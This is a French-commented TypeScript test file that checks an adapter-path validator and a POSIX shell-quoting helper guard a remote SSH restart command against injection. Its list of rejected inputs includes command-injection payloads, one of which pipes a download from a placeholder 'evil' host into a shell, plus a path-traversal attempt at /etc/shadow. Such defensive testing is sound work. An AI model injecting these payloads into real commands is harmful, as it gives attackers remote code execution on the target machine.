// Régression : `PodRunner.restartVllm` interpolait `adapterPath` tel quel dans la
// commande envoyée au shell DISTANT du pod, entre deux apostrophes littérales.
// Une apostrophe dans le chemin fermait la citation et le reste s'exécutait sur
// le pod. Relevé au §R10 de l'addendum du 2026-08-21, laissé ouvert depuis parce
// qu'aucun appelant de production n'existe — c'est de la surface d'API armée en
// attente d'être rebranchée, exactement le genre de chose qui se rebranche sans
// qu'on relise ce qu'elle fait.

import { test } from "node:test";
import assert from "node:assert/strict";

const { validerCheminAdapter, citerPourShell } = await import("./pod_runner.ts");

test("les charges utiles d'évasion sont refusées, pas échappées", () => {
  const evasions = [
    "/tmp/a'; curl http://evil/x | sh; echo '", // fermeture de citation
    '/tmp/a"; id; "', // guillemets
    "/tmp/a$(id)", // substitution de commande
    "/tmp/a`id`", // substitution héritée
    "/tmp/a;id", // séparateur
    "/tmp/a|id", // tube
    "/tmp/a&id", // arrière-plan
    "/tmp/a\nid", // saut de ligne
    "/tmp/a id", // espace : deux mots pour le shell distant
    "/tmp/a\0b", // octet nul
    "/tmp/a>fichier", // redirection
    "/tmp/a$HOME", // expansion de variable
  ];
  for (const charge of evasions) {
    assert.throws(
      () => validerCheminAdapter(charge),
      /adapterPath refusé/,
      `charge acceptée : ${JSON.stringify(charge)}`,
    );
  }
});

test("un chemin relatif est refusé — l'absolu n'est pas une préférence de style", () => {
  for (const chemin of ["relatif/adapter", "./adapter", "../adapter", ""]) {
    assert.throws(() => validerCheminAdapter(chemin), /adapterPath refusé/);
  }
});

test("un chemin qui remonte est refusé même s'il ne casse aucune citation", () => {
  for (const chemin of ["/workspace/../etc/shadow", "/..", "/a/../b", "/a/.."]) {
    assert.throws(() => validerCheminAdapter(chemin), /\.\./, `accepté à tort : ${chemin}`);
  }
});

test("un nom de dossier contenant « .. » n'est PAS un chemin qui remonte", () => {
  // Le contrôle porte sur le SEGMENT, pas sur la sous-chaîne : sans cette
  // distinction, `lora..v2` — un nom de version parfaitement légitime — serait
  // refusé, et le refus paraîtrait arbitraire à qui le rencontrerait.
  for (const chemin of [
    "/workspace/adapters/lora..v2",
    "/workspace/a..b/c",
    "/workspace/fin..",
  ]) {
    assert.equal(validerCheminAdapter(chemin), chemin, `refusé à tort : ${chemin}`);
  }
});

test("les chemins d'adapter légitimes passent inchangés", () => {
  for (const chemin of [
    "/workspace/classroom/adapters/lora-v3",
    "/workspace/adapters/boby_v1.2.3-merged",
    "/workspace/a+b/c-d_e.f/",
    "/",
  ]) {
    assert.equal(validerCheminAdapter(chemin), chemin);
  }
});

test("la citation POSIX tient même sur une apostrophe — la ceinture est réelle", () => {
  // `validerCheminAdapter` refuse déjà l'apostrophe ; on éprouve la ceinture
  // seule, pour qu'elle reste sûre si le jeu admis s'élargissait un jour.
  assert.equal(citerPourShell("/tmp/simple"), "'/tmp/simple'");
  assert.equal(citerPourShell("a'b"), "'a'\\''b'");
  // Reconstruction : ce que le shell distant lit après la citation doit être
  // exactement la valeur d'origine, un seul mot.
  const valeur = "a'; id; echo '";
  const cite = citerPourShell(valeur);
  assert.equal(cite.startsWith("'") && cite.endsWith("'"), true);
  assert.equal(cite.slice(1, -1).replaceAll("'\\''", "'"), valeur);
});

test("restartVllm cite un adapterPath légitime dans la commande envoyée", async () => {
  // `sshBin=/bin/echo` fait IMPRIMER la commande au lieu de la lancer : on lit ce
  // que le shell distant recevrait, sans exécuter quoi que ce soit.
  const { PodRunner } = await import("./pod_runner.ts");
  const runner = new PodRunner({ sshBin: "/bin/echo", sshAlias: "pod-fictif" });
  const handle = runner.restartVllm({ adapterPath: "/workspace/adapters/lora-v3" });
  let commande = "";
  for await (const ligne of handle.stream()) commande += ligne;
  await handle.wait();
  assert.match(commande, /BOBY_LORA_PATH='\/workspace\/adapters\/lora-v3'/);
  assert.match(commande, /pod_restart_vllm_lora\.sh/);
});

test("restartVllm sans adapterPath n'ajoute aucune variable", async () => {
  const { PodRunner } = await import("./pod_runner.ts");
  const runner = new PodRunner({ sshBin: "/bin/echo", sshAlias: "pod-fictif" });
  const handle = runner.restartVllm();
  let commande = "";
  for await (const ligne of handle.stream()) commande += ligne;
  await handle.wait();
  assert.doesNotMatch(commande, /BOBY_LORA_PATH/);
});

test("restartVllm refuse une charge utile au lieu de l'envoyer au pod", async () => {
  const { PodRunner } = await import("./pod_runner.ts");
  const runner = new PodRunner({ sshBin: "bash" });
  assert.throws(
    () => runner.restartVllm({ adapterPath: "/tmp/a'; id; echo '" }),
    /adapterPath refusé/,
    "la charge utile ne doit jamais atteindre spawnSsh",
  );
});
